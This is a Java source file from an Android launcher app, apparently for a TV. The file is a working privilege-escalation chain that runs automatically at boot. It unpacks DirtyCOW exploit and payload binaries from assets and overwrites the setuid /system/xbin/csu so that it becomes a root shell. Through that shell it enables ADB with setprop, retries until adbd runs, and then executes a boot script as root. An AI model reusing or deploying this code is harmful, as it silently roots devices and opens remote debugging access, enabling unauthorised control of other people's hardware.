package com.natexu.simplelauncher;

import android.content.Context;
import android.os.Handler;
import android.os.Looper;
import android.util.Log;

import java.io.BufferedReader;
import java.io.File;
import java.io.FileOutputStream;
import java.io.FileReader;
import java.io.InputStream;
import java.util.Date;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

/**
 * 开机提权链（全部不落盘到系统分区，重启即还原）：
 *   1. 从 assets 释放 dirtycow / payload 到本应用私有目录
 *   2. DirtyCOW 把 /system/xbin/csu（setuid root）的页缓存换成 payload → csu 变成"读 stdin 的 root sh"
 *   3. 经 csu 以 root 执行 setprop persist.service.adb.enable 1 → init 拉起 adbd
 * 进桌面和开机自启（BootListener）都从 startAsync 进；8765 的 /probe 直接调 go。
 */
final class Boot {
    static final String CSU = "/system/xbin/csu";

    /** 提权链跑完后的回调，在主线程执行。 */
    interface Done {
        void onDone(String log);
    }

    private static final Handler MAIN = new Handler(Looper.getMainLooper());
    private static final Object STATE_LOCK = new Object();
    private static final Object EXEC_LOCK = new Object();
    private static final Pattern WRITE_STATS = Pattern.compile("写成功=(\\d+) 写失败=(\\d+)");

    private static Thread bootThread;
    private static String lastLog = "";
    private static boolean attempted;
    private static boolean scriptRan;
    private static volatile boolean debugEnabled = true;

    private Boot() {}

    static void setDebugEnabled(boolean enabled) {
        debugEnabled = enabled;
    }

    static void syncDebug(Context ctx) {
        if (ctx != null) debugEnabled = BootLauncher.isDebugModeEnabled(ctx);
    }

    /** 仅在调试模式开启时写 logcat。 */
    static void log(String s) {
        if (debugEnabled) Log.i("SimpleLauncherBoot", s);
    }

    static void postDelayed(Runnable r, long ms) {
        MAIN.postDelayed(r, ms);
    }

    /** 这条链成功的标志：adbd 在跑。 */
    static boolean ok(String log) {
        return log.contains("adbd=running");
    }

    /**
     * 后台跑提权链，跑完在主线程回调 done（可为 null）。attempts > 1 时没成功就隔 15 秒再试——
     * 开机自启那条路没人在电视前点「手动重试」，只能靠自己再试。
     * 同一时刻只跑一条：已有在跑的就不再起（done 不为 null 时改挂到那一条上，用它跑完的结果回调）。
     * 返回 true = 新起了一条。
     */
    static boolean startAsync(final Context ctx, final int attempts, final Done done) {
        final Thread running;
        synchronized (STATE_LOCK) {
            if (bootThread != null && bootThread.isAlive()) {
                running = bootThread;
            } else {
                running = null;
                final Context app = ctx.getApplicationContext();
                bootThread = new Thread() {
                    @Override
                    public void run() {
                        String log = "";
                        for (int i = 1; i <= attempts; i++) {
                            log = go(app, app.getFilesDir());
                            if (ok(log) || i == attempts) break;
                            try {
                                Thread.sleep(15000);
                            } catch (InterruptedException ignored) {
                            }
                        }
                        synchronized (STATE_LOCK) {
                            lastLog = log;
                            attempted = true;
                        }
                        // 开机脚本每个进程只跑一次：adbd 掉了看门狗重跑提权链时不再重复
                        if (ok(log) && markScript()) {
                            String s = BootScript.run(app.getFilesDir());
                            log = log + s;
                            synchronized (STATE_LOCK) {
                                lastLog = log;
                            }
                        }
                        post(done, log);
                    }
                };
                bootThread.setName("nx-boot");
                bootThread.start();
            }
        }
        if (running != null) {
            if (done != null) {
                Thread waiter = new Thread() {
                    @Override
                    public void run() {
                        try {
                            running.join();
                        } catch (InterruptedException ignored) {
                        }
                        post(done, lastLog());
                    }
                };
                waiter.setDaemon(true);
                waiter.start();
            }
            return false;
        }
        return true;
    }

    static boolean chainRunning() {
        synchronized (STATE_LOCK) {
            return bootThread != null && bootThread.isAlive();
        }
    }

    static boolean attempted() {
        synchronized (STATE_LOCK) {
            return attempted;
        }
    }

    static String lastLog() {
        synchronized (STATE_LOCK) {
            return lastLog;
        }
    }

    static String lastLog(File filesDir) {
        String s = lastLog();
        if (s.length() > 0) return s;
        return IoUtils.readText(new File(filesDir, "boot.log"));
    }

    private static boolean markScript() {
        synchronized (STATE_LOCK) {
            if (scriptRan) return false;
            scriptRan = true;
            return true;
        }
    }

    private static void post(final Done done, final String log) {
        if (done == null) return;
        MAIN.post(new Runnable() {
            @Override
            public void run() {
                done.onDone(log);
            }
        });
    }

    /** 同步跑一遍，返回日志。使用独立 EXEC_LOCK 串行执行，不阻塞 UI 线程查询状态。 */
    static String go(Context ctx, File filesDir) {
        synchronized (EXEC_LOCK) {
            syncDebug(ctx);
            StringBuilder sb = new StringBuilder();
            try {
                File dc = extract(ctx, "dirtycow", filesDir);
                File pl = extract(ctx, "payload", filesDir);
                Exec.Result r = Exec.exec("sh", "chmod 755 " + dc + " " + pl, 10);
                if (r.exit != 0) sb.append("chmod: exit=").append(r.exit).append(' ').append(r.out).append('\n');

                for (int attempt = 1; attempt <= 3; attempt++) {
                    // 先看 csu 是不是已经是 payload（本次开机已经打过）
                    r = Exec.runArgv("id\nexit\n", 15, CSU);
                    if (r.out.contains("uid=0")) {
                        sb.append("csu 已是 root\n");
                        break;
                    }
                    sb.append("  csu 原样: exit=").append(r.exit).append(" out=").append(r.out.trim()).append('\n');
                    r = Exec.runArgv(null, 45, dc.getPath(), CSU, pl.getPath(), "20");
                    boolean patched = r.out.contains("PATCHED");
                    int ok = -1, fail = -1;
                    Matcher m = WRITE_STATS.matcher(r.out);
                    if (m.find()) { ok = Integer.parseInt(m.group(1)); fail = Integer.parseInt(m.group(2)); }
                    sb.append("dirtycow 第").append(attempt).append("次: ").append(patched ? "PATCHED" : "未成功")
                            .append(" 写成功=").append(ok).append(" 写失败=").append(fail).append('\n');
                    if (r.error != null) sb.append("  ").append(r.error).append('\n');
                    sb.append("  dirtycow exit=").append(r.exit).append(" timedOut=").append(r.timedOut).append('\n');
                    if (!patched) sb.append("  dirtycow 原始输出:\n").append(r.out).append('\n');
                    if (!patched) {
                        if (!r.timedOut && ok == 0 && fail > 0) continue;  // 整轮全 EFAULT 的偶发情况，重打一次
                        break;
                    }
                }
                // setprop 之后 init 是异步拉 adbd 的，等一下再读服务状态；"adbd=running" 是成功的标志（见 ok）
                r = Exec.runArgv("id\nsetprop persist.service.adb.enable 1\nsleep 1\necho adbd=$(getprop init.svc.adbd)\nexit\n", 15, CSU);
                sb.append("csu: ").append(r.out.trim().replace('\n', ' ')).append('\n');
                if (r.error != null) sb.append("  ").append(r.error).append('\n');
            } catch (Throwable t) {
                sb.append("异常: ").append(Exec.stack(t)).append('\n');
            }
            String result = sb.toString();
            try {
                IoUtils.writeBytes(new File(filesDir, "boot.log"), result.getBytes("UTF-8"), false);
            } catch (Throwable ignored) {
            }
            // 调试模式开启时另存历史日志（只留最近 32KB），便于排查开机前几十秒的提权情况
            if (debugEnabled) {
                try {
                    File h = new File(filesDir, "chain-history.log");
                    if (h.length() > 32 * 1024) h.delete();
                    String entry = "---- " + new Date() + " uptime=" + uptimeSec() + "s ok=" + ok(result) + "\n" + result;
                    IoUtils.writeBytes(h, entry.getBytes("UTF-8"), true);
                } catch (Throwable ignored) {
                }
            }
            log(result);
            return result;
        }
    }

    private static String uptimeSec() {
        BufferedReader r = null;
        try {
            r = new BufferedReader(new FileReader("/proc/uptime"));
            String line = r.readLine();
            return line != null ? line.split(" ")[0] : "?";
        } catch (Exception e) {
            return "?";
        } finally {
            IoUtils.closeQuietly(r);
        }
    }

    private static File extract(Context ctx, String name, File dir) throws Exception {
        File f = new File(dir, name);
        byte[] buf = new byte[8192];
        InputStream in = null;
        FileOutputStream out = null;
        try {
            in = ctx.getAssets().open(name);
            out = new FileOutputStream(f);
            int n;
            while ((n = in.read(buf)) > 0) out.write(buf, 0, n);
        } finally {
            IoUtils.closeQuietly(in);
            IoUtils.closeQuietly(out);
        }
        return f;
    }
}
